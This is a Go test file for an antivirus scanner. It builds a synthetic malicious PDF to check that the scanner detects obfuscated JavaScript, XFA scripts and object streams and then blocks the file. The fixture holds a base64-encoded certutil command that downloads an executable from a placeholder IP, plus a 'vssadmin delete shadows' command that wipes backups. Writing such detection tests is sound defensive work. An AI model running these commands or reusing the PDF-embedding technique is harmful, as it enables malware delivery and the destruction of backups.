package av

import (
	"bytes"
	"compress/zlib"
	"encoding/base64"
	"testing"
)

func v2PDFZlib(data []byte) []byte {
	var z bytes.Buffer
	zw := zlib.NewWriter(&z)
	_, _ = zw.Write(data)
	_ = zw.Close()
	return z.Bytes()
}

func v2TestPDFObjStmXFA() []byte {
	payload := "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"
	js := "var s = atob('" + base64.StdEncoding.EncodeToString([]byte(payload)) + "'); eval(s);"
	objStm := "<< /Type /ObjStm /N 1 /First 9 >> 1 0 << /S /JavaScript /JS 2 0 R /OpenAction true /XFA 3 0 R >>"
	xfa := "<xfa:datasets><xfa:script>vssadmin delete shadows /all /quiet</xfa:script></xfa:datasets>"
	var out bytes.Buffer
	out.WriteString("%PDF-1.7\n")
	streams := [][]byte{[]byte(objStm), []byte(js), []byte(xfa)}
	for i, s := range streams {
		z := v2PDFZlib(s)
		out.WriteString("10 ")
		out.WriteByte(byte('0' + i))
		out.WriteString(" obj\n<< /Filter /FlateDecode /Length ")
		out.WriteString("999 >>\nstream\n")
		out.Write(z)
		out.WriteString("\nendstream\nendobj\n")
	}
	out.WriteString("%%EOF\n")
	return out.Bytes()
}
func v2HasSignal(list []string, want string) bool {
	for _, s := range list {
		if s == want {
			return true
		}
	}
	return false
}

func TestV2Iter3PDFObjStmXFA(t *testing.T) {
	r := avScanBytes(t, "objstm.pdf", v2TestPDFObjStmXFA(), nil)
	if len(r.Files) == 0 || r.Files[0].Analysis == nil || r.Files[0].Analysis.PDF == nil {
		t.Fatalf("missing PDF analysis: %+v", r.Files)
	}
	p := r.Files[0].Analysis.PDF
	if !p.JavaScript || !p.OpenAction || !p.XFA || !p.ObfuscatedJS || !v2HasSignal(p.Signals, "object_stream") || !v2HasSignal(p.Signals, "xfa_script") {
		t.Fatalf("ObjStm/XFA analysis incomplete: %+v", p)
	}
	if !hasFinding(r, "PDF_OBFUSCATED_JAVASCRIPT", "objstm.pdf", "decoded stream") || !(r.State == "blocked") {
		t.Fatalf("ObjStm/XFA finding missing: %+v", r.Findings)
	}
}
